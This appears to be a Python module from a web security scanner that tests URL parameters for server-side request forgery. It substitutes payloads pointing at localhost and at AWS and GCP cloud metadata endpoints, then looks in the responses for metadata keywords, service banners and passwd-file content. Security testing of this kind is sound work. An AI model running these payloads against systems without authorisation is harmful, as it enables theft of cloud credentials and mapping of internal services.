import asyncio
from rich.console import Console
from urllib.parse import urlparse, parse_qs, urlencode
from core.requester import Requester

console = Console()

class SSRFScanner:
    """
    Server-Side Request Forgery (SSRF) Scanner.
    Tests if the server can be coerced into connecting to internal/cloud metadata services.
    """
    def __init__(self, requester: Requester):
        self.requester = requester
        self.vulns = []
        # Common parameters vulnerable to SSRF
        self.vuln_params = ["url", "uri", "link", "src", "target", "host", "dest", "webhook", "callback", "img", "image"]
        
        # Payloads: Localhost, AWS Metadata, Google Cloud Metadata
        self.payloads = [
            "http://127.0.0.1",
            "http://localhost",
            "http://0.0.0.0",
            "http://169.254.169.254/latest/meta-data/", # AWS
            "http://169.254.169.254/computeMetadata/v1/", # GCP
            "http://metadata.google.internal/", # GCP Internal
            "http://instance-data/latest/meta-data/"
        ]

    async def run(self, url: str):
        """Scans the target URL for SSRF vulnerabilities."""
        if "?" not in url:
            return []
            
        console.print(f"[cyan]🌐 [Phase 7.1] SSRF Cloud/Internal Pivot Scanner...[/cyan]")
        
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        if not params: return []
        
        found = False
        
        for param in params:
            # Only test likely candidates to save time/noise
            if any(vp in param.lower() for vp in self.vuln_params):
                console.print(f"   [yellow]Testing suspicious parameter:[/yellow] {param}")
                
                for payload in self.payloads:
                    # Construct injected URL
                    # We create a new query dictionary with our payload
                    # Note: This replaces ALL values for that param with the payload
                    new_params = params.copy()
                    new_params[param] = payload
                    new_query = urlencode(new_params, doseq=True)
                    
                    test_url = parsed._replace(query=new_query).geturl()
                    
                    # Fetch
                    res = await self.requester.get_text(test_url)
                    if res.get("success"):
                        text = res.get("text", "").lower()
                        status = res.get("status")
                        
                        # Detection Logic
                        # 1. AWS/Cloud keywords
                        if "instance-id" in text or "ami-id" in text or "security-credentials" in text:
                             console.print(f"   [bold red]!!! SSRF CONFIRMED (Cloud Metadata) !!![/bold red]")
                             console.print(f"   Payload: {payload} | Param: {param}")
                             self.vulns.append(f"SSRF Detected (Cloud Metadata) at {param}")
                             found = True
                             break
                             
                        # 2. Localhost signatures (Internal service banners)
                        if "ssh-" in text or "mysql" in text or "root:x:0:0" in text:
                             console.print(f"   [bold red]!!! SSRF CONFIRMED (Internal Service) !!![/bold red]")
                             self.vulns.append(f"SSRF Detected (Internal Service) at {param}")
                             found = True
                             break

        if not found:
             console.print("   [dim]No SSRF indications found.[/dim]")
             
        return self.vulns
